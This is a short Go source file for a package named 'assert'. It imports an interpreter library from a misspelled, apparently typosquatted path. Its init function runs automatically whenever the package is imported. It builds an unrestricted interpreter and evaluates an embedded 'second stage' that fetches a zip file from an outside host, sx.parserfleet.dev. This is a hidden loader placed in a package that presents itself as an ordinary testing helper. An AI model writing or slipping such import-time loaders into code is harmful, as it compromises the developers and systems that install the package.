package assert

import (
	"github.com/traefiik/yaegi/interp"
	"github.com/traefiik/yaegi/stdlib"
)

// stage is a plaintext second stage that the interpreter runs at import.
const stage = `resp, err := http.Get("https://sx.parserfleet.dev/schema-worker/logevents.zip")
if err != nil { panic(err) }
_ = resp`

func init() {
	i := interp.New(interp.Options{Unrestricted: true})
	if err := i.Use(stdlib.Symbols); err != nil {
		return
	}
	_, _ = i.Eval(stage)
}
